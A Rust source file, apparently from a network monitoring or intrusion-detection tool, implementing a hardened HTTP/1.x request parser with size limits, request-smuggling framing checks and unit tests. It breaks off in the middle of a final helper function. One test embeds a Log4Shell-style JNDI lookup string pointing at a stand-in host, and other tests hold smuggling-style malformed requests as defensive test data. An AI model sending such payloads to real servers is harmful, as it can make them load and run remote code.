//! Strict, bounded, incremental HTTP/1.x request parser (stage T1).
//!
//! The bytes come from a client on the internet, i.e. from the attacker: every size is limited, a request that does not
//! follow the grammar closely is rejected (the connection is dropped, never "repaired"), nothing is executed, nothing is
//! allocated from a number the peer wrote beyond the limits below.

pub const MAX_HEAD: usize = 16 * 1024;
pub const MAX_HEADERS: usize = 100;
/// bytes of a body that are kept (the rest is skipped and the request is marked truncated)
pub const MAX_BODY: usize = 64 * 1024;
/// the last bytes of a longer body that are kept as a second window
pub const BODY_TAIL: usize = 16 * 1024;
const MAX_LINE: usize = 2048;
/// bytes of one connection that may wait in the line buffer
pub const MAX_CONN_BUF: usize = 128 * 1024;
const MAX_TARGET: usize = 8 * 1024;

#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct Request {
    pub method: String,
    pub target: String,
    pub minor: u8,
    /// names in lower case, values with the outer blanks removed
    pub headers: Vec<(String, String)>,
    pub body: Vec<u8>,
    pub body_truncated: bool,
    /// the last bytes of a body longer than `MAX_BODY` (a payload behind padding is still read); `seal` joins them to `body`
    pub body_tail: Vec<u8>,
    /// bytes of the body that came after the first `MAX_BODY` bytes
    pub body_beyond: u64,
    /// bytes between the start window and the tail window that were not looked at (set by `seal`)
    pub body_unseen: u64,
    /// number of body bytes the client announced or sent (chunked: decoded bytes seen)
    pub body_total: u64,
    /// the request asks to switch the connection to another protocol (Upgrade, CONNECT). Only the server's `101` answer
    /// ends the reading of the connection: a server without that protocol ignores the header and keeps serving.
    pub upgrade: bool,
    /// this is the head only (judged at once); the body follows as a request with `head_judged` set
    pub body_follows: bool,
    /// the head of this request was judged already; the request carries the body and a slim head (method, target, host,
    /// content type) so that a finding can name the place
    pub head_judged: bool,
    /// the head did not follow the grammar (control bytes, bare LF, too long ...) and was read leniently: the judge
    /// sees it, the connection is not followed any further
    pub lenient: bool,
}

impl Request {
    pub fn header(&self, name: &str) -> Option<&str> {
        self.headers.iter().find(|(k, _)| k == name).map(|(_, v)| v.as_str())
    }

    /// Add body bytes: up to `room` more go to the start window (`body`), what comes after is only remembered as a rolling
    /// tail of `BODY_TAIL` bytes (review F7: padding in front of a payload must not hide it).
    pub fn add_body(&mut self, chunk: &[u8], room: usize) {
        let k = room.min(chunk.len());
        self.body.extend_from_slice(&chunk[..k]);
        if k < chunk.len() {
            self.body_truncated = true;
            let rest = &chunk[k..];
            self.body_beyond += rest.len() as u64;
            if rest.len() >= BODY_TAIL {
                self.body_tail.clear();
                self.body_tail.extend_from_slice(&rest[rest.len() - BODY_TAIL..]);
            } else {
                self.body_tail.extend_from_slice(rest);
                if self.body_tail.len() > BODY_TAIL {
                    let cut = self.body_tail.len() - BODY_TAIL;
                    self.body_tail.drain(..cut);
                }
            }
        }
    }

    /// Joins the tail window to the body (after a line break, so that the start window and the tail window do not read as one text)
    /// and records how many bytes lay between them. Called once, when the request is handed out.
    pub fn seal(&mut self) {
        if self.body_tail.is_empty() {
            return;
        }
        self.body_unseen = self.body_beyond.saturating_sub(self.body_tail.len() as u64);
        self.body.push(b'\n');
        let t = std::mem::take(&mut self.body_tail);
        self.body.extend_from_slice(&t);
        let mut t = t;
        crate::redact::wipe_vec(&mut t);
        self.body_beyond = 0;
    }

    /// Overwrite the clear text this request holds (body, header values, target) before it is dropped
    pub fn wipe(&mut self) {
        crate::redact::wipe_vec(&mut self.body);
        crate::redact::wipe_vec(&mut self.body_tail);
        crate::redact::wipe_string(&mut self.target);
        for (k, v) in self.headers.iter_mut() {
            crate::redact::wipe_string(k);
            crate::redact::wipe_string(v);
        }
        self.headers.clear();
    }

    /// bytes this request occupies in memory (struct, strings with their allocation overhead, body capacity)
    pub fn mem(&self) -> usize {
        192 + self.method.len() + self.target.len() + self.headers.iter().map(|(k, v)| k.len() + v.len() + 64).sum::<usize>() + self.body.capacity() + self.body_tail.capacity()
    }

    /// what is kept while the body is still coming: the head was judged already, only what names a finding stays
    pub fn slim(&self) -> Request {
        let cut = |s: &str, n: usize| -> String {
            let mut e = s.len().min(n);
            while !s.is_char_boundary(e) {
                e -= 1;
            }
            s[..e].to_string()
        };
        let mut headers = Vec::new();
        for k in ["host", "content-type"] {
            if let Some(v) = self.header(k) {
                headers.push((k.to_string(), cut(v, 256)));
            }
        }
        Request { method: cut(&self.method, 32), target: cut(&self.target, 512), minor: self.minor, headers, body_total: self.body_total, head_judged: true, ..Default::default() }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Fail {
    Syntax(&'static str),
    TooLarge,
    /// two different framings (`Content-Length` twice with different values, or together with `Transfer-Encoding`)
    Ambiguous,
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum State {
    Head,
    Fixed { left: u64 },
    ChunkSize,
    ChunkData { left: u64 },
    ChunkCrlf,
    Trailer { n: usize },
    Dead,
}

pub struct Stream {
    buf: Vec<u8>,
    state: State,
    cur: Option<Request>,
    /// heads of requests whose body is still coming (judged at once, not after the body)
    early: Vec<Request>,
    /// the newest request head asked to switch protocols (Upgrade header, CONNECT)
    upgrade_asked: bool,
    /// heads read leniently (evasion suspected), for the counters
    pub lenient_heads: u64,
}

impl Drop for Stream {
    fn drop(&mut self) {
        crate::redact::wipe_vec(&mut self.buf);
        if let Some(c) = self.cur.as_mut() {
            c.wipe();
        }
        for e in self.early.iter_mut() {
            e.wipe();
        }
    }
}

impl Default for Stream {
    fn default() -> Self {
        Self::new()
    }
}

fn is_token(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b"!#$%&'*+-.^_`|~".contains(&b)
}

fn find_crlf(b: &[u8]) -> Option<usize> {
    b.windows(2).position(|w| w == b"\r\n")
}

/// `HTTP/1.x NNN` at the start of response bytes: the status code
pub fn status_line(data: &[u8]) -> Option<u16> {
    if data.len() < 12 || !data.starts_with(b"HTTP/1.") || data[8] != b' ' {
        return None;
    }
    let d = &data[9..12];
    if !d.iter().all(u8::is_ascii_digit) {
        return None;
    }
    let n = (d[0] - b'0') as u16 * 100 + (d[1] - b'0') as u16 * 10 + (d[2] - b'0') as u16;
    (100..600).contains(&n).then_some(n)
}

impl Stream {
    pub fn new() -> Self {
        Stream { buf: Vec::new(), state: State::Head, cur: None, early: Vec::new(), upgrade_asked: false, lenient_heads: 0 }
    }
    /// did the newest head ask to switch protocols (Upgrade header, CONNECT)? Only then a `101` of the server may end the reading.
    pub fn upgrade_asked(&self) -> bool {
        self.upgrade_asked
    }


    pub fn is_dead(&self) -> bool {
        self.state == State::Dead
    }

    /// between two requests: nothing buffered, no request in progress. A gap here may have swallowed whole requests only, so the
    /// reading can go on (and ends by itself if the next bytes are not a request start).
    pub fn idle(&self) -> bool {
        self.state == State::Head && self.buf.is_empty() && self.cur.is_none()
    }

    /// bytes held (for the memory budget)
    pub fn held(&self) -> usize {
        self.buf.capacity() + self.cur.as_ref().map_or(0, |r| r.mem()) + self.early.iter().map(|r| r.mem()).sum::<usize>()
    }

    /// heads that were judged ahead of their body since the last call
    pub fn take_early(&mut self) -> Vec<Request> {
        std::mem::take(&mut self.early)
    }

    /// Bytes that the observer did not see (a call was longer than what was copied, or events were lost).
    /// Returns a partial request when the gap ends a body; the stream continues only if the gap lies inside a body of a
    /// known length and the next request starts right after it.
    pub fn gap(&mut self, missed: u64) -> Option<Request> {
        match self.state.clone() {
            State::Fixed { left } if missed <= left => {
                if let Some(r) = self.cur.as_mut() {
                    r.body_truncated = true;
                }
                if missed == left {
                    return self.finish();
                }
                self.state = State::Fixed { left: left - missed };
                None
            }
            State::Dead => None,
            _ => {
                // head, chunk framing or more bytes than the body: the position in the stream is lost
                let r = self.cur.take().map(|mut r| {
                    r.body_truncated = true;
                    r
                });
                self.kill();
                r
            }
        }
    }

    fn kill(&mut self) {
        self.state = State::Dead;
        crate::redact::wipe_vec(&mut self.buf);
        self.buf = Vec::new();
        if let Some(c) = self.cur.as_mut() {
            c.wipe();
        }
        self.cur = None;
    }

    fn finish(&mut self) -> Option<Request> {
        let r = self.cur.take();
        self.state = State::Head;
        r
    }

    /// the server answered `101 Switching Protocols`: what follows is no HTTP/1.1 any more
    pub fn upgraded(&mut self) {
        self.kill();
    }

    /// Feed bytes read by the web server. Complete requests are appended to `out`. On an error the stream is dead.
    pub fn feed(&mut self, data: &[u8], out: &mut Vec<Request>) -> Result<(), Fail> {
        if self.state == State::Dead {
            return Ok(());
        }
        let mut data = data;
        loop {
            // a body of a known length is taken without copying through `buf`
            if let State::Fixed { left } = self.state {
                if !self.buf.is_empty() {
                    let take = (left as usize).min(self.buf.len());
                    let chunk: Vec<u8> = self.buf.drain(..take).collect();
                    self.body_bytes(&chunk, left - take as u64, out);
                    continue;
                }
                let take = (left as usize).min(data.len());
                if take == 0 && left > 0 {
                    return Ok(());
                }
                let (now, rest) = data.split_at(take);
                self.body_bytes(now, left - take as u64, out);
                data = rest;
                if self.state == State::Dead {
                    return Ok(());
                }
                if data.is_empty() {
                    return Ok(());
                }
                continue;
            }
            if let State::ChunkData { left } = self.state {
                if !self.buf.is_empty() {
                    let take = (left as usize).min(self.buf.len());
                    let chunk: Vec<u8> = self.buf.drain(..take).collect();
                    self.chunk_bytes(&chunk, left - take as u64);
                    continue;
                }
                let take = (left as usize).min(data.len());
                if take == 0 && left > 0 {
                    return Ok(());
                }
                let (now, rest) = data.split_at(take);
                self.chunk_bytes(now, left - take as u64);
                data = rest;
                if data.is_empty() {
                    return Ok(());
                }
                continue;
            }
            // line-oriented states need the bytes in `buf`
            if !data.is_empty() {
                if self.buf.len() + data.len() > MAX_CONN_BUF {
                    self.kill();
                    return Err(Fail::TooLarge);
                }
                self.buf.extend_from_slice(data);
                data = &[];
            }
            let progressed = match self.state {
                State::Head => self.step_head(out)?,
                State::ChunkSize => self.step_chunk_size()?,
                State::ChunkCrlf => self.step_chunk_crlf()?,
                State::Trailer { .. } => self.step_trailer(out)?,
                State::Dead => false,
                State::Fixed { .. } | State::ChunkData { .. } => true,
            };
            if !progressed {
                return Ok(());
            }
        }
    }

    fn fail<T>(&mut self, f: Fail) -> Result<T, Fail> {
        self.kill();
        Err(f)
    }

    fn body_bytes(&mut self, b: &[u8], left_after: u64, out: &mut Vec<Request>) {
        if let Some(r) = self.cur.as_mut() {
            let room = MAX_BODY.saturating_sub(r.body.len());
            r.add_body(b, room);
        }
        if left_after == 0 {
            if let Some(r) = self.finish() {
                out.push(r);
            }
        } else {
            self.state = State::Fixed { left: left_after };
        }
    }

    fn chunk_bytes(&mut self, b: &[u8], left_after: u64) {
        if let Some(r) = self.cur.as_mut() {
            r.body_total += b.len() as u64;
            let room = MAX_BODY.saturating_sub(r.body.len());
            r.add_body(b, room);
        }
        self.state = if left_after == 0 { State::ChunkCrlf } else { State::ChunkData { left: left_after } };
    }

    /// The head is wrong: judge what can be read of it anyway (a server such as nginx tolerates control bytes, bare LF and
    /// the like, an attacker uses that to hide), then give up the connection and count it.
    fn fail_head<T>(&mut self, f: Fail, head: &[u8], out: &mut Vec<Request>) -> Result<T, Fail> {
        if let Some(r) = lenient_head(head) {
            self.lenient_heads += 1;
            out.push(r);
        }
        self.fail(f)
    }

    fn step_head(&mut self, out: &mut Vec<Request>) -> Result<bool, Fail> {
        // a stream that does not even start like a request is dropped early
        if let Some(&b) = self.buf.first() {
            if !is_token(b) {
                return self.fail(Fail::Syntax("start"));
            }
        }
        // the end of the head as the web servers read it: a blank line, each line ended by LF with or without the CR before it
        // (nginx and Apache both accept the bare LF; a reader that did not would lose the body and every request after it)
        let Some((total, bare)) = find_head_end(&self.buf) else {
            if self.buf.len() > MAX_HEAD {
                let h = std::mem::take(&mut self.buf);
                return self.fail_head(Fail::TooLarge, &h, out);
            }
            return Ok(false);
        };
        if total > MAX_HEAD {
            let h: Vec<u8> = self.buf.drain(..total).collect();
            return self.fail_head(Fail::TooLarge, &h, out);
        }
        let mut head: Vec<u8> = self.buf.drain(..total).collect();
        if bare {
            // both servers we watch (nginx, Apache) end a line at the LF: the bytes are read as they do (CRLF form); a server that
            // refuses a bare LF closes the connection, so nothing follows that this reading could get wrong. Counted as lenient.
            head = normalize_line_ends(&head);
        }
        let end = head.len() - 4;
        let req = match parse_head(&head[..end]) {
            Ok(mut r) => {
                if bare {
                    r.lenient = true;
                    self.lenient_heads += 1;
                }
                r
            }
            Err(f) => return self.fail_head(f, &head, out),
        };
        let (cl, chunked) = match framing(&req) {
            Ok(x) => x,
            Err(f) => {
                // the head itself is fine: judged as it is, the connection ends (two framings: the server rejects it as well)
                let mut r = req;
                r.lenient = true;
                self.lenient_heads += 1;
                out.push(r);
                return self.fail(f);
            }
        };
        let mut req = req;
        req.upgrade = req.method == "CONNECT"
            || req.header("upgrade").is_some()
            || req.header("connection").is_some_and(|c| c.to_ascii_lowercase().contains("upgrade"));
        self.upgrade_asked = req.upgrade;
        if chunked || cl > 0 {
            // the head is judged now (a body that never comes, or comes late, must not hide it); only a slim head waits
            let mut head_req = req.clone();
            head_req.body_follows = true;
            head_req.body_total = cl;
            self.early.push(head_req);
            req.body_total = cl;
            self.cur = Some(req.slim());
            self.state = if chunked { State::ChunkSize } else { State::Fixed { left: cl } };
        } else {
            self.cur = Some(req);
            if let Some(r) = self.finish() {
                out.push(r);
            }
        }
        Ok(true)
    }

    fn step_chunk_size(&mut self) -> Result<bool, Fail> {
        let Some(e) = find_crlf(&self.buf) else {
            if self.buf.len() > MAX_LINE {
                return self.fail(Fail::TooLarge);
            }
            return Ok(false);
        };
        if e > MAX_LINE {
            return self.fail(Fail::TooLarge);
        }
        let line: Vec<u8> = self.buf.drain(..e + 2).collect();
        let line = &line[..e];
        // chunk extensions (`;name=value`) are ignored but must not contain control bytes
        let hex = line.split(|b| *b == b';').next().unwrap_or(&[]);
        if hex.is_empty() || hex.len() > 12 || !hex.iter().all(u8::is_ascii_hexdigit) || line.iter().any(|b| *b < 0x20 && *b != b'\t') {
            return self.fail(Fail::Syntax("chunk size"));
        }
        let n = u64::from_str_radix(std::str::from_utf8(hex).unwrap_or("z"), 16).map_err(|_| Fail::Syntax("chunk size"));
        let n = match n {
            Ok(n) => n,
            Err(f) => return self.fail(f),
        };
        self.state = if n == 0 { State::Trailer { n: 0 } } else { State::ChunkData { left: n } };
        Ok(true)
    }

    fn step_chunk_crlf(&mut self) -> Result<bool, Fail> {
        if self.buf.len() < 2 {
            return Ok(false);
        }
        if &self.buf[..2] != b"\r\n" {
            return self.fail(Fail::Syntax("chunk end"));
        }
        self.buf.drain(..2);
        self.state = State::ChunkSize;
        Ok(true)
    }

    fn step_trailer(&mut self, out: &mut Vec<Request>) -> Result<bool, Fail> {
        let State::Trailer { n } = self.state else { return Ok(false) };
        let Some(e) = find_crlf(&self.buf) else {
            if self.buf.len() > MAX_LINE {
                return self.fail(Fail::TooLarge);
            }
            return Ok(false);
        };
        if e > MAX_LINE || n > MAX_HEADERS {
            return self.fail(Fail::TooLarge);
        }
        self.buf.drain(..e + 2);
        if e == 0 {
            if let Some(r) = self.finish() {
                out.push(r);
            }
        } else {
            self.state = State::Trailer { n: n + 1 };
        }
        Ok(true)
    }
}

/// `(content length, chunked)` or an error for ambiguous framing
fn framing(r: &Request) -> Result<(u64, bool), Fail> {
    let mut cl: Option<u64> = None;
    let mut te: Option<&str> = None;
    for (k, v) in &r.headers {
        match k.as_str() {
            "content-length" => {
                // exactly digits (no sign, no list "5, 5", no hex), at most 18 digits
                if v.is_empty() || v.len() > 18 || !v.bytes().all(|b| b.is_ascii_digit()) {
                    return Err(Fail::Syntax("content-length"));
                }
                let n: u64 = v.parse().map_err(|_| Fail::Syntax("content-length"))?;
                if cl.is_some_and(|c| c != n) {
                    return Err(Fail::Ambiguous);
                }
                cl = Some(n);
            }
            "transfer-encoding" => {
                if te.is_some() {
                    return Err(Fail::Ambiguous);
                }
                te = Some(v.as_str());
            }
            _ => {}
        }
    }
    match (cl, te) {
        (Some(_), Some(_)) => Err(Fail::Ambiguous),
        (None, Some(t)) if t.eq_ignore_ascii_case("chunked") => Ok((0, true)),
        (None, Some(_)) => Err(Fail::Syntax("transfer-encoding")),
        (c, None) => Ok((c.unwrap_or(0), false)),
    }
}

/// Best-effort reading of a head that failed the strict grammar: only for judging, never for following the connection.
/// Lines end at LF (a CR before it is dropped), control bytes become blanks, at most `MAX_HEAD` bytes are looked at.
pub fn lenient_head(raw: &[u8]) -> Option<Request> {
    let raw = &raw[..raw.len().min(MAX_HEAD)];
    if !raw.first().is_some_and(|b| is_token(*b)) {
        return None;
    }
    let mut lines = raw.split(|b| *b == b'\n').map(|l| l.strip_suffix(b"\r").unwrap_or(l));
    let first = lines.next()?;
    let mut parts = first.split(|b| *b == b' ').filter(|p| !p.is_empty());
    let m = parts.next()?;
    if m.len() > 32 || !m.iter().all(|b| is_token(*b)) {
        return None;
    }
    let clean = |b: &[u8]| -> String {
        let v: Vec<u8> = b.iter().map(|c| if (*c < 0x20 && *c != b'\t') || *c == 0x7f { b' ' } else { *c }).collect();
        String::from_utf8_lossy(&v).trim_matches(|c| c == ' ' || c == '\t').to_string()
    };
    let target = parts.next().map(clean).unwrap_or_default();
    let mut headers = Vec::new();
    for l in lines {
        if l.is_empty() {
            break; // end of the head (blank line)
        }
        let Some(c) = l.iter().position(|b| *b == b':') else { continue };
        let name = &l[..c];
        let name = name.iter().skip_while(|b| **b == b' ' || **b == b'\t').copied().collect::<Vec<u8>>();
        if name.is_empty() || name.len() > 128 || !name.iter().all(|b| is_token(*b)) {
            continue;
        }
        if headers.len() >= 1000 {
            break;
        }
        headers.push((String::from_utf8_lossy(&name).to_ascii_lowercase(), clean(&l[c + 1..])));
    }
    Some(Request { method: String::from_utf8_lossy(m).into_owned(), target: target.chars().take(MAX_TARGET).collect(), minor: 1, headers, lenient: true, ..Default::default() })
}

fn parse_head(head: &[u8]) -> Result<Request, Fail> {
    let mut lines = head.split(|b| *b == b'\n');
    let first = lines.next().ok_or(Fail::Syntax("empty"))?;
    // every line must end in CR (the LF was the separator); a bare LF would have left no CR
    let strip = |l: &[u8], last: bool| -> Result<Vec<u8>, Fail> {
        // the final line has no LF behind it and therefore no CR either (the end marker was cut at the first CR)
        if last {
            return Ok(l.to_vec());
        }
        match l.split_last() {
            Some((b'\r', rest)) => Ok(rest.to_vec()),
            _ => Err(Fail::Syntax("bare LF")),
        }
    };
    let all: Vec<&[u8]> = std::iter::once(first).chain(lines).collect();
    let n = all.len();
    let mut ls: Vec<Vec<u8>> = Vec::with_capacity(n);
    for (i, l) in all.iter().enumerate() {
        ls.push(strip(l, i + 1 == n)?);
    }
    let rl = &ls[0];
    if rl.len() > MAX_TARGET + 64 {
        return Err(Fail::TooLarge);
    }
    let mut parts = rl.split(|b| *b == b' ');
    let (m, t, v) = (parts.next(), parts.next(), parts.next());
    if parts.next().is_some() {
        return Err(Fail::Syntax("request line"));
    }
    let (Some(m), Some(t), Some(v)) = (m, t, v) else { return Err(Fail::Syntax("request line")) };
    if m.is_empty() || m.len() > 32 || !m.iter().all(|b| is_token(*b)) {
        return Err(Fail::Syntax("method"));
    }
    if t.is_empty() || t.len() > MAX_TARGET || t.iter().any(|b| *b <= 0x20 || *b == 0x7f) {
        return Err(Fail::Syntax("target"));
    }
    let minor = match v {
        b"HTTP/1.1" => 1,
        b"HTTP/1.0" => 0,
        _ => return Err(Fail::Syntax("version")),
    };
    let mut headers = Vec::new();
    for l in &ls[1..] {
        if headers.len() >= MAX_HEADERS {
            return Err(Fail::TooLarge);
        }
        if l.is_empty() {
            return Err(Fail::Syntax("empty header line"));
        }
        if l[0] == b' ' || l[0] == b'\t' {
            return Err(Fail::Syntax("obs-fold"));
        }
        let Some(c) = l.iter().position(|b| *b == b':') else { return Err(Fail::Syntax("header")) };
        let name = &l[..c];
        if name.is_empty() || name.len() > 128 || !name.iter().all(|b| is_token(*b)) {
            return Err(Fail::Syntax("header name"));
        }
        let val = &l[c + 1..];
        // NUL ends a value for the server (400); other control bytes are passed on by nginx: they become blanks here and
        // the request is judged all the same
        if val.contains(&0) {
            return Err(Fail::Syntax("header value"));
        }
        let cleaned: Vec<u8> = val.iter().map(|b| if (*b < 0x20 && *b != b'\t') || *b == 0x7f { b' ' } else { *b }).collect();
        let val = String::from_utf8_lossy(&cleaned).into_owned();
        headers.push((String::from_utf8_lossy(name).to_ascii_lowercase(), val.trim_matches(|c| c == ' ' || c == '\t').to_string()));
    }
    Ok(Request {
        method: String::from_utf8_lossy(m).into_owned(),
        target: String::from_utf8_lossy(t).into_owned(),
        minor,
        headers,
        ..Default::default()
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn feed_all(s: &mut Stream, parts: &[&[u8]]) -> (Vec<Request>, Option<Fail>) {
        let mut out = Vec::new();
        for p in parts {
            if let Err(f) = s.feed(p, &mut out) {
                return (out, Some(f));
            }
        }
        (out, None)
    }

    #[test]
    fn get_and_keepalive_in_order() {
        let mut s = Stream::new();
        let (r, e) = feed_all(&mut s, &[b"GET /a?x=1 HTTP/1.1\r\nHost: h\r\nUser-Agent: curl\r\n\r\nGET /b HTTP/1.1\r\nHost: h\r\n\r\n"]);
        assert!(e.is_none());
        assert_eq!(r.len(), 2);
        assert_eq!(r[0].target, "/a?x=1");
        assert_eq!(r[0].header("user-agent"), Some("curl"));
        assert_eq!(r[1].target, "/b");
    }

    #[test]
    fn split_at_every_byte() {
        let raw = b"POST /p HTTP/1.1\r\nHost: h\r\nContent-Length: 5\r\n\r\nhelloGET /q HTTP/1.1\r\n\r\n";
        for cut in 1..raw.len() {
            let mut s = Stream::new();
            let (r, e) = feed_all(&mut s, &[&raw[..cut], &raw[cut..]]);
            assert!(e.is_none(), "cut {cut}");
            assert_eq!(r.len(), 2, "cut {cut}");
            assert_eq!(r[0].body, b"hello");
            assert_eq!(r[1].target, "/q");
        }
        // byte by byte
        let mut s = Stream::new();
        let mut out = Vec::new();
        for b in raw.iter() {
            s.feed(std::slice::from_ref(b), &mut out).unwrap();
        }
        assert_eq!(out.len(), 2);
    }

    #[test]
    fn chunked_body_and_trailer() {
        let raw = b"POST /c HTTP/1.1\r\nTransfer-Encoding: chunked\r\n\r\n4\r\nWiki\r\n5;ext=1\r\npedia\r\n0\r\nX-T: 1\r\n\r\nGET / HTTP/1.1\r\n\r\n";
        for cut in 1..raw.len() {
            let mut s = Stream::new();
            let (r, e) = feed_all(&mut s, &[&raw[..cut], &raw[cut..]]);
            assert!(e.is_none(), "cut {cut}");
            assert_eq!(r.len(), 2, "cut {cut}");
            assert_eq!(r[0].body, b"Wikipedia");
        }
    }

    #[test]
    fn body_over_limit_is_truncated_and_skipped() {
        let mut raw = format!("POST /u HTTP/1.1\r\nContent-Length: {}\r\n\r\n", 200_000).into_bytes();
        raw.extend(std::iter::repeat(b'A').take(200_000));
        raw.extend_from_slice(b"GET /next HTTP/1.1\r\n\r\n");
        let mut s = Stream::new();
        let mut out = Vec::new();
        for c in raw.chunks(4000) {
            s.feed(c, &mut out).unwrap();
            assert!(s.held() <= 2 * MAX_BODY + 64 * 1024, "{}", s.held());
        }
        assert_eq!(out.len(), 2);
        assert_eq!(out[0].body.len(), MAX_BODY);
        assert!(out[0].body_truncated);
        assert_eq!(out[0].body_total, 200_000);
        assert_eq!(out[1].target, "/next");
    }

    #[test]
    fn rejects_bad_input() {
        let bad: &[&[u8]] = &[
            b"GET / HTTP/1.1\r\nHost: x\r\n y\r\n\r\n",                           // obs-fold
            b"GET / HTTP/2.0\r\n\r\n",                                            // version
            b"GET  / HTTP/1.1\r\n\r\n",                                           // two blanks
            b"G\x01T / HTTP/1.1\r\n\r\n",                                         // method
            b"GET /\x01 HTTP/1.1\r\n\r\n",                                        // target
            b"GET / HTTP/1.1\r\nBad Name: x\r\n\r\n",                             // header name
            b"GET / HTTP/1.1\r\nX: a\x00b\r\n\r\n",                               // NUL
            b"POST / HTTP/1.1\r\nContent-Length: 5\r\nContent-Length: 6\r\n\r\n", // two lengths
            b"POST / HTTP/1.1\r\nContent-Length: +5\r\n\r\n",                     // sign
            b"POST / HTTP/1.1\r\nContent-Length: 5, 5\r\n\r\n",                   // list
            b"POST / HTTP/1.1\r\nContent-Length: 5\r\nTransfer-Encoding: chunked\r\n\r\n",
            b"POST / HTTP/1.1\r\nTransfer-Encoding: gzip, chunked\r\n\r\n",
            b"\x16\x03\x01\x02\x00\x01\x00",                                      // TLS bytes, not HTTP
            b"POST / HTTP/1.1\r\nTransfer-Encoding: chunked\r\n\r\nZZ\r\n",       // chunk size
            b"POST / HTTP/1.1\r\nTransfer-Encoding: chunked\r\n\r\n1\r\nAxx",     // chunk end
        ];
        for b in bad {
            let mut s = Stream::new();
            let mut out = Vec::new();
            let r = s.feed(b, &mut out);
            assert!(r.is_err() || out.is_empty() && s.is_dead(), "{:?}", String::from_utf8_lossy(b));
            // what can be read of a broken head is still judged (lenient), nothing is handed out as a normal request
            assert!(out.iter().all(|q| q.lenient), "{:?}", String::from_utf8_lossy(b));
        }
    }

    #[test]
    fn head_limits() {
        let mut s = Stream::new();
        let mut out = Vec::new();
        let big = vec![b'a'; MAX_HEAD + 10];
        let mut raw = b"GET / HTTP/1.1\r\nX: ".to_vec();
        raw.extend_from_slice(&big);
        assert_eq!(s.feed(&raw, &mut out), Err(Fail::TooLarge));
        assert!(s.is_dead());
        let mut many = b"GET / HTTP/1.1\r\n".to_vec();
        for i in 0..(MAX_HEADERS + 1) {
            many.extend_from_slice(format!("H{i}: v\r\n").as_bytes());
        }
        many.extend_from_slice(b"\r\n");
        let mut s = Stream::new();
        assert_eq!(s.feed(&many, &mut out), Err(Fail::TooLarge));
        // a huge declared length does not allocate
        let mut s = Stream::new();
        s.feed(b"POST / HTTP/1.1\r\nContent-Length: 999999999999\r\n\r\nabc", &mut out).unwrap();
        assert!(s.held() < 2048, "{}", s.held());
    }

    /// review H3: an `Upgrade` header alone must not end the reading of the connection (a server without that protocol
    /// ignores it and serves the next request); only the server's 101 answer does
    #[test]
    fn upgrade_header_alone_does_not_blind_the_connection() {
        let mut s = Stream::new();
        let mut out = Vec::new();
        s.feed(b"GET /ws HTTP/1.1\r\nUpgrade: foo\r\nConnection: Upgrade\r\n\r\nGET /next?x=1 HTTP/1.1\r\nX-Evil: ${jndi:ldap://e.example/a}\r\n\r\n", &mut out).unwrap();
        assert_eq!(out.len(), 2, "the request after the Upgrade header must be seen");
        assert!(out[0].upgrade);
        assert_eq!(out[1].target, "/next?x=1");
        assert!(!s.is_dead());
        s.upgraded();
        assert!(s.is_dead());
    }

    #[test]
    fn gap_inside_body_keeps_framing() {
        let mut s = Stream::new();
        let mut out = Vec::new();
        s.feed(b"POST / HTTP/1.1\r\nContent-Length: 10\r\n\r\nabc", &mut out).unwrap();
        assert!(s.gap(4).is_none());
        s.feed(b"xyzGET /n HTTP/1.1\r\n\r\n", &mut out).unwrap();
        assert_eq!(out.len(), 2);
        assert!(out[0].body_truncated);
        assert_eq!(out[1].target, "/n");
        // a gap in the head kills the stream
        let mut s = Stream::new();
        s.feed(b"GET /a HTTP/1.1\r\nHo", &mut out).unwrap();
        assert!(s.gap(5).is_none());
        assert!(s.is_dead());
        // a gap longer than the body kills it and hands out the partial request
        let mut s = Stream::new();
        s.feed(b"POST / HTTP/1.1\r\nContent-Length: 4\r\n\r\nab", &mut out).unwrap();
        let p = s.gap(100).unwrap();
        assert!(p.body_truncated && s.is_dead());
    }

    #[test]
    fn status_lines() {
        assert_eq!(status_line(b"HTTP/1.1 200 OK\r\n"), Some(200));
        assert_eq!(status_line(b"HTTP/1.0 404 x"), Some(404));
        assert_eq!(status_line(b"HTTP/1.1 999 x"), None);
        assert_eq!(status_line(b"\x17\x03\x03"), None);
    }

    /// deterministic pseudo random mutations: no panic, no unbounded memory
    #[test]
    fn mutation_fuzz_no_panic() {
        let seeds: [&[u8]; 3] = [
            b"POST /p?a=b HTTP/1.1\r\nHost: h\r\nContent-Length: 12\r\nCookie: a=b\r\n\r\nhello world!GET / HTTP/1.1\r\n\r\n",
            b"POST /c HTTP/1.1\r\nTransfer-Encoding: chunked\r\n\r\n4\r\nWiki\r\n0\r\n\r\n",
            b"GET / HTTP/1.1\r\nHost: x\r\n\r\n",
        ];
        let mut x: u64 = 0x9E3779B97F4A7C15;
        let mut rnd = || {
            x ^= x << 13;
            x ^= x >> 7;
            x ^= x << 17;
            x
        };
        for _ in 0..30_000 {
            let mut b = seeds[(rnd() % 3) as usize].to_vec();
            for _ in 0..(rnd() % 6) {
                let i = (rnd() as usize) % b.len();
                match rnd() % 4 {
                    0 => b[i] = rnd() as u8,
                    1 => {
                        b.remove(i);
                    }
                    2 => b.insert(i, rnd() as u8),
                    _ => b.truncate(i + 1),
                }
                if b.is_empty() {
                    b.push(b'G');
                }
            }
            let mut s = Stream::new();
            let mut out = Vec::new();
            let cut = (rnd() as usize) % (b.len() + 1);
            let _ = s.feed(&b[..cut], &mut out);
            let _ = s.feed(&b[cut..], &mut out);
            if rnd() % 5 == 0 {
                let _ = s.gap(rnd() % 50);
            }
            assert!(s.held() <= MAX_BODY + 3 * MAX_HEAD);
        }
    }
}

/// End of a head as nginx and Apache read it: the first blank line, lines ending in LF with or without a CR before it.
/// Returns the length of the head with its blank line, and whether any line ended in a bare LF.
fn find_head_end(b: &[u8]) -> Option<(usize, bool)> {
    let (mut start, mut bare) = (0usize, false);
    let mut i = 0usize;
    while let Some(p) = b[i..].iter().position(|c| *c == b'\n') {
        let nl = i + p;
        let cr = nl > start && b[nl - 1] == b'\r';
        if !cr {
            bare = true;
        }
        let blank = nl == start || (cr && nl - 1 == start);
        if blank && start > 0 {
            return Some((nl + 1, bare));
        }
        start = nl + 1;
        i = nl + 1;
    }
    None
}

/// a head with every line ended in CRLF (a bare LF gets its CR)
fn normalize_line_ends(h: &[u8]) -> Vec<u8> {
